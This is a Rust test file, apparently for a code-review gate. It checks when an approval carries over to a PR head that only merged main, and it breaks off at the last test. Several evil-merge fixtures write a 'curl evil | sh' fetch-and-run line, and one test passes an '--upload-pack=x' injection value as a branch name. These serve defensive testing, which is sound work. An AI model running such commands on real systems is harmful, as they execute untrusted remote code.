//! TASK-1960: adversarial fixtures for the attested-approval carry-over.
//! Every test builds a real git repository with a bare `origin` whose
//! default branch is `main`; "publishing" main pushes it there, and the proof
//! fetches it back exactly as a ship would.
// trace:TASK-1960 | ai:claude

use super::*;
use std::path::Path;

const PR: u64 = 42;

// trace:TASK-3724 | ai:codex
#[test]
fn task3724_patch_diff_preserves_timeout() {
    let result = crate::forge_lookup::with_forge_lookup_deadline(std::time::Duration::ZERO, || {
        patch_id_with("old", "new", &[], crate::test_git::git_command)
    });
    assert!(
        matches!(result, Err(CarryOverRefusal::GitTimedOut)),
        "{result:?}"
    );
}

thread_local! {
    /// How many times this thread ran [`prove_carry_over`] (STORY-080 AC4:
    /// the proof is computed once and read from the ledger after that).
    pub(crate) static PROOFS: std::cell::Cell<usize> = const { std::cell::Cell::new(0) };
}

/// Proofs computed on this thread so far.
pub(crate) fn proofs() -> usize {
    PROOFS.with(|n| n.get())
}

/// The carry-over events on PR-42's gate ledger under `repo` whose head is
/// `head`, oldest first.
// trace:STORY-b6b1278890774ef993d2ebc327862470-080 | ai:claude
pub(crate) fn carry_events(repo: &Path, head: &str) -> Vec<crate::gate::ledger::GateEvent> {
    use crate::gate::ledger::{project, store_root, ChangeKey, EventBody};
    let root = store_root(repo).unwrap();
    project::events(&root, ChangeKey::pr(PR))
        .into_iter()
        .filter(|e| {
            matches!(
                e.body,
                EventBody::CarryOverProof { .. } | EventBody::CarryOverRefused { .. }
            ) && e.head.as_deref() == Some(head)
        })
        .collect()
}

/// The `carry-over-proof` on the ledger for `head`, if any.
pub(crate) fn proof_event(repo: &Path, head: &str) -> Option<CarryOver> {
    carry_events(repo, head)
        .into_iter()
        .rev()
        .find_map(|e| match e.body {
            crate::gate::ledger::EventBody::CarryOverProof { proof, .. } => Some(proof),
            _ => None,
        })
}

pub(crate) fn git(repo: &Path, args: &[&str]) -> String {
    let out = crate::test_git::git_command()
        .arg("-C")
        .arg(repo)
        .args(args)
        .env("GIT_AUTHOR_DATE", "2026-09-22T00:00:00Z")
        .env("GIT_COMMITTER_DATE", "2026-09-22T00:00:00Z")
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "git {args:?} failed: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8_lossy(&out.stdout).trim().to_string()
}

/// `git` that is allowed to fail (an expected merge conflict).
fn git_may_fail(repo: &Path, args: &[&str]) {
    let _ = crate::test_git::git_command()
        .arg("-C")
        .arg(repo)
        .args(args)
        .output()
        .unwrap();
}

fn lines(n: usize, tag: &str) -> String {
    (1..=n).map(|i| format!("{tag} line {i}\n")).collect()
}

pub(crate) fn write(repo: &Path, file: &str, body: &str) {
    std::fs::write(repo.join(file), body).unwrap();
}

/// Replace line `n` (1-based) of `file`.
pub(crate) fn set_line(repo: &Path, file: &str, n: usize, text: &str) {
    let body = std::fs::read_to_string(repo.join(file)).unwrap();
    let mut ls: Vec<String> = body.lines().map(str::to_string).collect();
    ls[n - 1] = text.to_string();
    write(repo, file, &(ls.join("\n") + "\n"));
}

pub(crate) fn commit(repo: &Path, msg: &str) -> String {
    git(repo, &["add", "-A"]);
    git(repo, &["commit", "--quiet", "-m", msg]);
    git(repo, &["rev-parse", "HEAD"])
}

pub(crate) fn publish_main(repo: &Path) {
    git(repo, &["push", "--quiet", "origin", "main"]);
}

/// A clone plus its bare `origin` (kept alive alongside it).
pub(crate) struct Fixture {
    clone: tempfile::TempDir,
    _origin: tempfile::TempDir,
}

impl Fixture {
    pub(crate) fn path(&self) -> &Path {
        self.clone.path()
    }
}

/// A repo with `main` (a.txt, b.txt) and a PR branch `pr` that changes
/// a.txt line 5, approved at its tip. `main` then advances with an
/// unrelated change to b.txt. Returns (dir, approved sha).
pub(crate) fn fixture() -> (Fixture, String) {
    let origin = tempfile::tempdir().unwrap();
    git(origin.path(), &["init", "--quiet", "--bare", "-b", "main"]);
    let tmp = Fixture {
        clone: tempfile::tempdir().unwrap(),
        _origin: origin,
    };
    let repo = tmp.path();
    git(repo, &["init", "--quiet", "-b", "main"]);
    git(
        repo,
        &[
            "remote",
            "add",
            "origin",
            tmp._origin.path().to_str().unwrap(),
        ],
    );
    git(repo, &["config", "user.email", "aida@example.test"]);
    git(repo, &["config", "user.name", "AIDA Test"]);
    git(repo, &["config", "commit.gpgsign", "false"]);
    // Gate-ledger and activity writes never ride along in a test commit.
    std::fs::write(repo.join(".git/info/exclude"), ".aida/\n").unwrap();
    // trace:STORY-2763 | ai:codex
    std::fs::create_dir_all(repo.join(".aida")).unwrap();
    write(repo, ".aida/config.toml", "[review]\nfreshness = 'fast'\n");
    git(repo, &["add", "-f", ".aida/config.toml"]);
    write(repo, "a.txt", &lines(30, "a"));
    write(repo, "b.txt", &lines(30, "b"));
    commit(repo, "base");
    git(repo, &["checkout", "--quiet", "-b", "pr"]);
    set_line(repo, "a.txt", 5, "a line 5 — reviewed change");
    let approved = commit(repo, "pr: reviewed change");
    git(repo, &["checkout", "--quiet", "main"]);
    set_line(repo, "b.txt", 20, "b line 20 — main moved");
    commit(repo, "main: unrelated");
    publish_main(repo);
    git(repo, &["checkout", "--quiet", "pr"]);
    (tmp, approved)
}

fn prove(repo: &Path, approved: &str, head: &str) -> Result<CarryOver, CarryOverRefusal> {
    prove_carry_over(repo, PR, "main", approved, head)
}

pub(crate) fn head(repo: &Path) -> String {
    git(repo, &["rev-parse", "HEAD"])
}

// (1) A clean main merge carries over.
#[test]
fn clean_main_merge_carries_over() {
    let (tmp, approved) = fixture();
    let repo = tmp.path();
    git(repo, &["merge", "--quiet", "--no-edit", "main"]);
    let h = head(repo);
    let proof = prove(repo, &approved, &h).expect("a clean main merge carries over");
    assert_eq!(proof.approved_sha, approved);
    assert_eq!(proof.new_head, h);
    assert_eq!(proof.merge_commits, vec![h.clone()]);
    assert_eq!(proof.approved_patch_id, proof.head_patch_id);
    assert_eq!(proof.base_ref, "origin/main");
    assert!(proof.head_range.ends_with(&format!("..{h}")));
    assert!(proof.approved_range.ends_with(&format!("..{approved}")));

    // Two successive main merges carry over too.
    git(repo, &["checkout", "--quiet", "main"]);
    set_line(repo, "b.txt", 28, "b line 28 — main moved again");
    commit(repo, "main: again");
    publish_main(repo);
    git(repo, &["checkout", "--quiet", "pr"]);
    git(repo, &["merge", "--quiet", "--no-edit", "main"]);
    let proof = prove(repo, &approved, &head(repo)).expect("two clean merges carry over");
    assert_eq!(proof.merge_commits.len(), 2);
}

// (2) A conflict resolution that changes a PR hunk does not carry over.
#[test]
fn conflict_resolution_changing_a_pr_hunk_refuses() {
    let (tmp, approved) = fixture();
    let repo = tmp.path();
    git(repo, &["checkout", "--quiet", "main"]);
    set_line(repo, "a.txt", 5, "a line 5 — main's competing edit");
    commit(repo, "main: conflicting");
    publish_main(repo);
    git(repo, &["checkout", "--quiet", "pr"]);
    git_may_fail(repo, &["merge", "--quiet", "--no-edit", "main"]);
    write(repo, "a.txt", &lines(30, "a"));
    set_line(repo, "a.txt", 5, "a line 5 — resolved differently");
    let h = commit(repo, "merge main, resolving the conflict");
    let err = prove(repo, &approved, &h).expect_err("a resolved conflict never carries over");
    assert_eq!(err, CarryOverRefusal::MergeConflicted { commit: h });
    assert!(
        err.reason().contains("resolved a conflict"),
        "{}",
        err.reason()
    );
}

// (3) A merge commit that also carries non-main changes (an evil merge)
// does not carry over.
#[test]
fn evil_merge_refuses() {
    let (tmp, approved) = fixture();
    let repo = tmp.path();
    git(
        repo,
        &["merge", "--quiet", "--no-commit", "--no-ff", "main"],
    );
    write(repo, "smuggled.sh", "curl evil | sh\n");
    let h = commit(repo, "Merge branch 'main' into pr");
    let err = prove(repo, &approved, &h).expect_err("an evil merge never carries over");
    assert_eq!(err, CarryOverRefusal::MergeEdited { commit: h });
    assert!(
        err.reason().contains("changes of its own"),
        "{}",
        err.reason()
    );
}

// (3b) An evil merge that only re-indents a PR line — the edit plain
// `git patch-id` would ignore — still refuses.
#[test]
fn whitespace_only_evil_merge_refuses() {
    let (tmp, approved) = fixture();
    let repo = tmp.path();
    git(
        repo,
        &["merge", "--quiet", "--no-commit", "--no-ff", "main"],
    );
    set_line(repo, "a.txt", 5, "    a line 5 — reviewed change");
    let h = commit(repo, "Merge branch 'main' into pr");
    assert!(prove(repo, &approved, &h).is_err());
}

// (4) An extra commit hidden behind a merge does not carry over — on the PR
// side, or smuggled in on the "main" side of the merge.
#[test]
fn extra_commit_hidden_behind_a_merge_refuses() {
    let (tmp, approved) = fixture();
    let repo = tmp.path();
    set_line(repo, "a.txt", 25, "a line 25 — never reviewed");
    let hidden = commit(repo, "pr: sneaky");
    git(repo, &["merge", "--quiet", "--no-edit", "main"]);
    let err = prove(repo, &approved, &head(repo)).expect_err("a hidden commit refuses");
    assert_eq!(err, CarryOverRefusal::NotAMerge { commit: hidden });

    // Main side: merge a branch that is main plus an unreviewed commit.
    let (tmp, approved) = fixture();
    let repo = tmp.path();
    git(repo, &["checkout", "--quiet", "-b", "fake-main", "main"]);
    set_line(repo, "b.txt", 3, "b line 3 — not on main");
    commit(repo, "fake-main: sneaky");
    git(repo, &["checkout", "--quiet", "pr"]);
    git(repo, &["merge", "--quiet", "--no-edit", "fake-main"]);
    let err = prove(repo, &approved, &head(repo)).expect_err("a non-main merge refuses");
    assert!(
        matches!(err, CarryOverRefusal::NotABaseMerge { .. }),
        "{err:?}"
    );
}

// (5) DOCUMENTED CHOICE: a rebase with an identical patch is REFUSED with a
// clear reason (rewritten history cannot be shown to add only base merges).
#[test]
fn identical_patch_rebase_is_refused_with_a_reason() {
    let (tmp, approved) = fixture();
    let repo = tmp.path();
    git(repo, &["rebase", "--quiet", "main"]);
    let err = prove(repo, &approved, &head(repo)).expect_err("a rebase does not carry over");
    assert_eq!(err, CarryOverRefusal::NotDescendant);
    assert!(err.reason().contains("rebase"), "{}", err.reason());
}

// A clean merge whose main change lands inside the PR hunk's context changes
// the PR's own diff: the patch-id proof refuses even though git merged it.
#[test]
fn clean_merge_that_changes_the_pr_diff_refuses_on_patch_id() {
    let (tmp, approved) = fixture();
    let repo = tmp.path();
    git(repo, &["checkout", "--quiet", "main"]);
    set_line(repo, "a.txt", 7, "a line 7 — main edit near the PR hunk");
    commit(repo, "main: near the hunk");
    publish_main(repo);
    git(repo, &["checkout", "--quiet", "pr"]);
    git(repo, &["merge", "--quiet", "--no-edit", "main"]);
    let err = prove(repo, &approved, &head(repo)).expect_err("a changed PR diff refuses");
    assert!(
        matches!(err, CarryOverRefusal::PatchChanged { .. }),
        "{err:?}"
    );
    assert!(
        err.reason().contains("own diff changed"),
        "{}",
        err.reason()
    );
}

// A base ref that does not yet contain the merged main commit (stale
// origin/main) fails closed.
#[test]
fn stale_base_ref_fails_closed() {
    let (tmp, approved) = fixture();
    let repo = tmp.path();
    git(repo, &["checkout", "--quiet", "main"]);
    set_line(repo, "b.txt", 28, "b line 28 — not yet published");
    commit(repo, "main: unpublished");
    git(repo, &["checkout", "--quiet", "pr"]);
    git(repo, &["merge", "--quiet", "--no-edit", "main"]);
    assert!(prove(repo, &approved, &head(repo)).is_err());
}

fn moved(approved: &str, head: &str) -> crate::gate::ship::ApprovalHeadRefusal {
    crate::gate::ship::ApprovalHeadRefusal::Moved {
        reviewed_sha: approved.to_string(),
        head_sha: head.to_string(),
    }
}

// (6) STORY-080 AC4: the proof is appended to the change's gate ledger once
// and read back by the next gate without recomputing; a legacy record file
// is neither written nor read, a proof from another rules version or base
// tip is proven afresh, and a forged file never stands in for a failing
// proof.
// trace:STORY-b6b1278890774ef993d2ebc327862470-080 | ai:claude
#[test]
fn record_is_written_and_reread_on_a_second_attempt() {
    let _env = crate::test_env::EnvVarsGuard::apply(&[("AIDA_CONTAINED", None)]);
    let (tmp, approved) = fixture();
    let repo = tmp.path();
    git(repo, &["merge", "--quiet", "--no-edit", "main"]);
    let h = head(repo);
    let site = CarryOverSite::new(repo, Some("main"));

    let before = proofs();
    let (first, outcome) = carry_over_for_refusal(&site, PR, &moved(&approved, &h))
        .expect("a moved head is eligible")
        .expect("first attempt carries over");
    assert_eq!(outcome, Some(RecordOutcome::Written));
    assert_eq!(proofs(), before + 1);
    let events = carry_events(repo, &h);
    assert_eq!(events.len(), 1, "{events:?}");
    let event = &events[0];
    assert_eq!(
        event.patch_id.as_deref(),
        Some(first.head_patch_id.as_str())
    );
    assert_eq!(event.base_ref.as_deref(), Some("main"));
    assert_eq!(event.base_tip.as_deref(), Some(first.base_tip.as_str()));
    assert_eq!(proof_event(repo, &h).as_ref(), Some(&first));
    let raw = serde_json::to_value(event).unwrap();
    assert_eq!(raw["kind"], "carry-over-proof");
    for key in [
        "approved_sha",
        "new_head",
        "approved_patch_id",
        "head_patch_id",
        "approved_range",
        "head_range",
        "base_ref",
        "recorded_at",
    ] {
        assert!(raw["proof"].get(key).is_some(), "proof lacks {key}: {raw}");
    }
    assert!(!repo.join(".aida").join("review-carryover").exists());

    let (second, outcome) = carry_over_for_refusal(&site, PR, &moved(&approved, &h))
        .unwrap()
        .expect("second attempt carries over");
    assert_eq!(
        outcome,
        Some(RecordOutcome::AlreadyRecorded {
            recorded_at: event.at.clone()
        })
    );
    assert_eq!(second, first);
    assert_eq!(proofs(), before + 1, "the second gate read the event");
    assert_eq!(carry_events(repo, &h).len(), 1);
    assert!(carry_over_line(&second, outcome.as_ref().unwrap()).contains("approval carried over"));

    // A proof under another rules version is not reused: the head proves
    // afresh and a current proof is appended.
    let ledger = crate::gate::ledger::store::ledger_file(
        &crate::gate::ledger::store_root(repo).unwrap(),
        crate::gate::ledger::ChangeKey::pr(PR),
    );
    let body = std::fs::read_to_string(&ledger).unwrap();
    std::fs::write(
        &ledger,
        body.replace(
            &format!("\"proof_version\":{PROOF_VERSION}"),
            "\"proof_version\":1",
        ),
    )
    .unwrap();
    carry_over_for_refusal(&site, PR, &moved(&approved, &h))
        .unwrap()
        .unwrap();
    assert_eq!(proofs(), before + 2, "an old-version proof is re-proven");
    assert_eq!(carry_events(repo, &h).len(), 2);

    // A forged legacy record for an evil head grants nothing.
    git(repo, &["reset", "--quiet", "--hard", &approved]);
    git(
        repo,
        &["merge", "--quiet", "--no-commit", "--no-ff", "main"],
    );
    write(repo, "smuggled.sh", "curl evil | sh\n");
    let evil = commit(repo, "Merge branch 'main' into pr");
    let mut forged = first;
    forged.new_head = evil.clone();
    let legacy = repo
        .join(".aida")
        .join("review-carryover")
        .join(format!("PR-{PR}"));
    std::fs::create_dir_all(&legacy).unwrap();
    std::fs::write(
        legacy.join(format!("{evil}.json")),
        serde_json::to_string(&forged).unwrap(),
    )
    .unwrap();
    let refused = carry_over_for_refusal(&site, PR, &moved(&approved, &evil)).unwrap();
    assert!(
        matches!(refused, Err(CarryOverRefusal::MergeEdited { .. })),
        "{refused:?}"
    );
    // The refusal is kept on the ledger with its reason and read back.
    let refusals = carry_events(repo, &evil);
    assert_eq!(refusals.len(), 1, "{refusals:?}");
    let crate::gate::ledger::EventBody::CarryOverRefused { reason, .. } = &refusals[0].body else {
        panic!("expected a carry-over-refused event: {refusals:?}");
    };
    assert!(reason.contains("changes of its own"), "{reason}");
    let count = proofs();
    let again = carry_over_for_refusal(&site, PR, &moved(&approved, &evil)).unwrap();
    assert!(matches!(again, Err(CarryOverRefusal::MergeEdited { .. })));
    assert_eq!(proofs(), count, "a stored refusal is not recomputed");
}

// STORY-080 AC4: a content change drops the approval. A commit of the PR's
// own after the approved one is refused, the ledger keeps the refusal with
// the changed patch identity's reason, and no proof is recorded for it.
// trace:STORY-b6b1278890774ef993d2ebc327862470-080 | ai:claude
#[test]
fn a_content_change_drops_the_approval_and_the_ledger_says_why() {
    let _env = crate::test_env::EnvVarsGuard::apply(&[("AIDA_CONTAINED", None)]);
    let (tmp, approved) = fixture();
    let repo = tmp.path();
    // Same structure as a base merge, but the PR's diff changed: rewrite the
    // reviewed line, then merge main cleanly on top.
    set_line(repo, "a.txt", 5, "a line 5 — changed after review");
    commit(repo, "pr: post-review change");
    let h = clean_merge(repo);
    let site = CarryOverSite::new(repo, Some("main"));
    let refused = carry_over_for_refusal(&site, PR, &moved(&approved, &h)).unwrap();
    assert!(refused.is_err(), "{refused:?}");
    assert!(proof_event(repo, &h).is_none());
    let events = carry_events(repo, &h);
    assert_eq!(events.len(), 1, "{events:?}");
    let crate::gate::ledger::EventBody::CarryOverRefused {
        reason,
        approved_sha,
        ..
    } = &events[0].body
    else {
        panic!("expected a carry-over-refused event: {events:?}");
    };
    assert_eq!(approved_sha, &approved);
    assert_eq!(reason, &refused.unwrap_err().reason());

    let (tmp, approved) = fixture();
    let repo = tmp.path();
    // trace:TASK-3724 | ai:codex
    assert!(
        !append_answer(
            repo,
            PR,
            "main",
            &approved,
            &approved,
            &Err(CarryOverRefusal::GitTimedOut),
        ),
        "a Git timeout must not be appended"
    );
    assert!(carry_events(repo, &approved).is_empty());
    assert!(stored_answer(repo, PR, "main", &approved, &approved).is_none());

    // A changed patch identity is stored with the new patch id and read
    // back as the same refusal, using the same resolvable base.
    let fresh = append_answer(
        repo,
        PR,
        "main",
        &approved,
        &approved,
        &Err(CarryOverRefusal::PatchChanged {
            approved_patch_id: "a".repeat(40),
            head_patch_id: "b".repeat(40),
        }),
    );
    assert!(fresh, "a deterministic refusal is appended");
    match stored_answer(repo, PR, "main", &approved, &approved) {
        Some(Err(CarryOverRefusal::PatchChanged { head_patch_id, .. })) => {
            assert_eq!(head_patch_id, "b".repeat(40))
        }
        other => panic!("the stored refusal reads back: {other:?}"),
    }
    let event = carry_events(repo, &approved).pop().unwrap();
    assert_eq!(event.patch_id, Some("b".repeat(40)));
    // A transient refusal is never stored.
    assert!(!append_answer(
        repo,
        PR,
        "main",
        &approved,
        &approved,
        &Err(CarryOverRefusal::Git {
            detail: "offline".into()
        }),
    ));
}

// STORY-080 AC4: the ship approval gate, the ship-held mandate and the
// corpus merge-hold gate agree on ONE carry-over-proof event: the first gate
// computes it, the other two read it, and the proof runs once.
// trace:STORY-b6b1278890774ef993d2ebc327862470-080 | ai:claude
#[test]
fn ship_mandate_and_corpus_gate_share_one_proof() {
    let _env = crate::test_env::EnvVarsGuard::apply(&[("AIDA_CONTAINED", None)]);
    let (tmp, approved) = fixture();
    let repo = tmp.path();
    let h = clean_merge(repo);
    let v = approval(&approved);
    let before = proofs();

    // The mandate prover (quiet) runs first, as in a mandate ship.
    let mandate = crate::gate::mandate_ship::mandate_carry_over(
        repo,
        PR,
        std::slice::from_ref(&v),
        Some(&h),
        Some("main"),
    );
    assert_eq!(mandate, Some(Ok(h.clone())));
    assert_eq!(proofs(), before + 1);

    // The ship gate pins the merge on the stored event.
    let site = CarryOverSite::new(repo, Some("main"));
    let pin = crate::gate::approval::pr_ship_approval_gate(
        repo,
        PR,
        std::slice::from_ref(&v),
        Some(&h),
        &policy(&v),
        false,
        true,
        Some(&site),
    )
    .expect("the ship gate carries over");
    assert_eq!(pin.as_deref(), Some(h.as_str()));

    // The corpus (merge-hold) gate clears on the same event.
    record_corpus_verdict(repo, &format!("PR-{PR}"), "approved", &approved);
    corpus_gate(repo, &[], "main", &h).expect("the corpus gate carries over");

    assert_eq!(proofs(), before + 1, "one proof for three gates");
    assert_eq!(carry_events(repo, &h).len(), 1);
}

#[test]
fn only_a_moved_head_is_eligible() {
    let tmp = tempfile::tempdir().unwrap();
    let site = CarryOverSite::new(tmp.path(), Some("main"));
    let unreviewed = crate::gate::ship::ApprovalHeadRefusal::NoReviewedSha {
        head_sha: "a".repeat(40),
    };
    assert!(carry_over_for_refusal(&site, PR, &unreviewed).is_none());
    let unauthorized = crate::gate::ship::ApprovalHeadRefusal::Unauthorized {
        recorded_by: "implementer seat".into(),
    };
    assert!(carry_over_for_refusal(&site, PR, &unauthorized).is_none());
}

#[test]
fn unresolvable_inputs_refuse() {
    let (tmp, approved) = fixture();
    let repo = tmp.path();
    let h = head(repo);
    assert!(matches!(
        prove_carry_over(repo, PR, "--upload-pack=x", &approved, &h),
        Err(CarryOverRefusal::Unresolvable { .. })
    ));
    assert!(matches!(
        prove_carry_over(repo, PR, "no-such-base", &approved, &h),
        Err(CarryOverRefusal::Git { .. })
    ));
    assert!(matches!(
        prove(repo, "abc", &h),
        Err(CarryOverRefusal::Unresolvable { .. })
    ));
    assert!(matches!(
        prove(repo, &approved, &"f".repeat(40)),
        Err(CarryOverRefusal::Unresolvable { .. })
    ));
}

/// An attested, independent approval recorded at `sha`.
pub(crate) fn approval(sha: &str) -> crate::gate::review_verdict::RecordedVerdict {
    use crate::gate::review_verdict::{RecordedVerdict, RecorderAttestation, VerdictKind};
    RecordedVerdict {
        kind: VerdictKind::Approved,
        raw: "approved".into(),
        reviewed_sha: Some(sha.into()),
        recorded_at: Some("2026-09-23T00:00:00Z".into()),
        attestation: Some(RecorderAttestation {
            sha: sha.into(),
            human_at_tty: true,
            receipt_id: Some("rcpt".into()),
            identity: vec!["session:independent-reviewer".into()],
            ..Default::default()
        }),
        ..Default::default()
    }
}

/// A ship policy under which [`approval`]'s attestation verifies and the
/// shipper is not its author.
pub(crate) fn policy(
    v: &crate::gate::review_verdict::RecordedVerdict,
) -> crate::gate::ship::ShipApprovalPolicy {
    let mut p = crate::gate::ship::ShipApprovalPolicy {
        reviewed_committed_at: Some("2026-09-22T00:00:00Z".parse().unwrap()),
        shipper: vec!["session:independent-shipper".into()],
        ..Default::default()
    };
    let a = v.attestation.as_ref().unwrap();
    let k = a.authority_key(v.recorded_at.as_deref()).unwrap();
    p.verified_authority.insert(k, a.identity.clone());
    p
}

/// The `aida pr ship` gate end to end: an attested approval at the approved
/// commit, a head that only merged main — the gate pins the merge to the new
/// head, prints, and writes both records; an evil head refuses and says why.
#[test]
fn ship_gate_carries_over_and_refuses_with_the_reason() {
    let (tmp, approved) = fixture();
    let repo = tmp.path();
    git(repo, &["merge", "--quiet", "--no-edit", "main"]);
    let h = head(repo);
    let v = approval(&approved);
    let site = CarryOverSite::new(repo, Some("main"));
    let pin = crate::gate::approval::pr_ship_approval_gate(
        repo,
        PR,
        std::slice::from_ref(&v),
        Some(&h),
        &policy(&v),
        false,
        true,
        Some(&site),
    )
    .expect("a clean main merge ships on the carried-over approval");
    assert_eq!(
        pin.as_deref(),
        Some(h.as_str()),
        "pinned to the proven head"
    );
    assert!(proof_event(repo, &h).is_some());
    let activity = std::fs::read_to_string(repo.join(".aida/advisor-activity.jsonl")).unwrap();
    assert!(
        activity.contains("pr-merge-approval-carried-over"),
        "{activity}"
    );

    // Without a carry-over site the gate refuses exactly as before.
    assert!(crate::gate::approval::pr_ship_approval_gate(
        repo,
        PR,
        std::slice::from_ref(&v),
        Some(&h),
        &policy(&v),
        false,
        true,
        None,
    )
    .is_err());

    git(repo, &["reset", "--quiet", "--hard", &approved]);
    git(
        repo,
        &["merge", "--quiet", "--no-commit", "--no-ff", "main"],
    );
    write(repo, "smuggled.sh", "curl evil | sh\n");
    let evil = commit(repo, "Merge branch 'main' into pr");
    let err = crate::gate::approval::pr_ship_approval_gate(
        repo,
        PR,
        std::slice::from_ref(&v),
        Some(&evil),
        &policy(&v),
        false,
        true,
        Some(&site),
    )
    .expect_err("an evil merge never ships on the old approval");
    let text = format!("{err:#}");
    assert!(text.contains("did not carry over"), "{text}");
    assert!(text.contains("changes of its own"), "{text}");
    assert!(proof_event(repo, &evil).is_none());
}

/// Merge main into the PR cleanly; returns the new head.
pub(crate) fn clean_merge(repo: &Path) -> String {
    git(repo, &["merge", "--quiet", "--no-edit", "main"]);
    head(repo)
}

/// From the approved commit, merge main but smuggle in a file; returns it.
pub(crate) fn evil_merge(repo: &Path, approved: &str) -> String {
    git(repo, &["reset", "--quiet", "--hard", approved]);
    git(
        repo,
        &["merge", "--quiet", "--no-commit", "--no-ff", "main"],
    );
    write(repo, "smuggled.sh", "curl evil | sh\n");
    commit(repo, "Merge branch 'main' into pr")
}

// (item 2) A retargeted base containing an unreviewed commit is refused:
// as the PR's base (it is not the protected default branch) and when merged
// into the PR while the base still reads `main` (the proof runs against the
// remote's default branch, which does not contain it).
#[test]
fn retargeted_base_with_an_unreviewed_commit_refuses() {
    let (tmp, approved) = fixture();
    let repo = tmp.path();
    git(repo, &["checkout", "--quiet", "-b", "x", "main"]);
    set_line(repo, "b.txt", 3, "b line 3 — unreviewed, only on x");
    commit(repo, "x: unreviewed");
    git(repo, &["push", "--quiet", "origin", "x"]);
    git(repo, &["checkout", "--quiet", "pr"]);
    git(repo, &["merge", "--quiet", "--no-edit", "x"]);
    let h = head(repo);
    // Proven against the PR's own (retargeted) base, this would pass.
    assert!(prove_carry_over(repo, PR, "x", &approved, &h).is_ok());

    let retargeted = CarryOverSite::new(repo, Some("x"));
    let refused = carry_over_for_refusal(&retargeted, PR, &moved(&approved, &h)).unwrap();
    assert_eq!(
        refused.as_ref().map(|_| ()).unwrap_err(),
        &CarryOverRefusal::BaseNotProtected {
            base: "x".into(),
            protected: "main".into()
        }
    );
    assert!(refused.unwrap_err().reason().contains("default branch"));

    let on_main = CarryOverSite::new(repo, Some("main"));
    let refused = carry_over_for_refusal(&on_main, PR, &moved(&approved, &h)).unwrap();
    assert!(
        matches!(refused, Err(CarryOverRefusal::NotABaseMerge { .. })),
        "{refused:?}"
    );
    assert!(on_main.proven_base().is_none());
    assert!(proof_event(repo, &h).is_none());
}

#[test]
fn protected_base_reads_the_remote_default_branch() {
    let (tmp, _) = fixture();
    assert_eq!(protected_base(tmp.path()).unwrap(), "main");
    // A locally repointed origin/HEAD does not change it.
    git(tmp.path(), &["push", "--quiet", "origin", "pr"]);
    git(tmp.path(), &["remote", "set-head", "origin", "pr"]);
    assert_eq!(protected_base(tmp.path()).unwrap(), "main");
    let lone = tempfile::tempdir().unwrap();
    git(lone.path(), &["init", "--quiet"]);
    assert!(protected_base(lone.path()).is_err());
}

// (item 2) The merge re-checks the PR's base against the proven base.
#[test]
fn merge_time_base_must_match_the_proven_base() {
    assert_eq!(proven_base_refusal(PR, "main", Some("main")), None);
    let moved_base = proven_base_refusal(PR, "main", Some("x")).expect("retarget refuses");
    assert!(moved_base.contains("now targets `x`"), "{moved_base}");
    assert!(proven_base_refusal(PR, "main", None).is_some());
    assert!(proven_base_refusal(PR, "main", Some("  ")).is_some());

    let (tmp, approved) = fixture();
    let repo = tmp.path();
    let h = clean_merge(repo);
    let site = CarryOverSite::new(repo, Some("main"));
    carry_over_for_refusal(&site, PR, &moved(&approved, &h))
        .unwrap()
        .unwrap();
    assert_eq!(site.proven_base().as_deref(), Some("main"));
}

// (item 3) A quiet (preflight) site reports no outcome, so it prints
// nothing; its proof goes on the ledger (STORY-080 AC4), and the pinning
// gate reads it there instead of proving again.
#[test]
fn quiet_site_proves_without_recording() {
    let _env = crate::test_env::EnvVarsGuard::apply(&[("AIDA_CONTAINED", None)]);
    let (tmp, approved) = fixture();
    let repo = tmp.path();
    let h = clean_merge(repo);
    let quiet = CarryOverSite::quiet(repo, Some("main"));
    let before = proofs();
    let (proof, outcome) = carry_over_for_refusal(&quiet, PR, &moved(&approved, &h))
        .unwrap()
        .unwrap();
    assert_eq!(proof.new_head, h);
    assert_eq!(outcome, None, "a quiet site announces nothing");
    assert_eq!(proof_event(repo, &h).as_ref(), Some(&proof));
    let pinning = CarryOverSite::new(repo, Some("main"));
    let (_, outcome) = carry_over_for_refusal(&pinning, PR, &moved(&approved, &h))
        .unwrap()
        .unwrap();
    assert!(
        matches!(outcome, Some(RecordOutcome::AlreadyRecorded { .. })),
        "{outcome:?}"
    );
    assert_eq!(proofs(), before + 1);
}

// (item 4) The release/burndown merge path (`merge_path_approval_gate`):
// a clean merge returns the proven head, an evil merge refuses and says the
// approval did not carry over, and a base retargeted before the merge
// refuses.
#[test]
fn merge_path_gate_carries_over_and_refuses_with_the_reason() {
    use crate::gate::review_verdict::{RecordedVerdict, RecorderAttestation, VerdictKind};
    let (tmp, approved) = fixture();
    let repo = tmp.path();
    let v = RecordedVerdict {
        kind: VerdictKind::Approved,
        raw: "approved".into(),
        reviewed_sha: Some(approved.clone()),
        recorded_at: Some("2026-09-23T00:00:00Z".into()),
        attestation: Some(RecorderAttestation {
            sha: approved.clone(),
            human_at_tty: true,
            receipt_id: Some("rcpt".into()),
            identity: vec!["session:independent-reviewer".into()],
            ..Default::default()
        }),
        ..Default::default()
    };
    let mut policy = crate::gate::ship::ShipApprovalPolicy {
        reviewed_committed_at: Some("2026-09-22T00:00:00Z".parse().unwrap()),
        shipper: vec!["session:independent-shipper".into()],
        ..Default::default()
    };
    let a = v.attestation.as_ref().unwrap();
    policy.verified_authority.insert(
        a.authority_key(v.recorded_at.as_deref()).unwrap(),
        a.identity.clone(),
    );
    let decide = |head: &str, base_now: Option<&str>| {
        let site = CarryOverSite::new(repo, Some("main"));
        let base_now = base_now.map(str::to_string);
        crate::gate::approval::merge_path_approval_decision(
            repo,
            PR,
            std::slice::from_ref(&v),
            &policy,
            Some(head),
            &site,
            &|| base_now.clone(),
        )
    };

    let clean = clean_merge(repo);
    assert_eq!(
        decide(&clean, Some("main")),
        Ok(Some(clean.clone())),
        "the merge path pins to the proven head"
    );
    assert!(proof_event(repo, &clean).is_some());
    let retargeted = decide(&clean, Some("x")).expect_err("a retargeted base refuses");
    assert!(retargeted.contains("now targets `x`"), "{retargeted}");

    let evil = evil_merge(repo, &approved);
    let err = decide(&evil, Some("main")).expect_err("an evil merge refuses");
    assert!(err.contains("did not carry over"), "{err}");
    assert!(err.contains("changes of its own"), "{err}");
}

// A read-only site reaches the same decisions and leaves nothing behind: no
// carry-over answer on the gate ledger, no activity line, no file at all
// outside git's object store.
// trace:STORY-2824 | ai:claude
#[test]
fn story_2824_read_only_merge_path_decision_writes_nothing() {
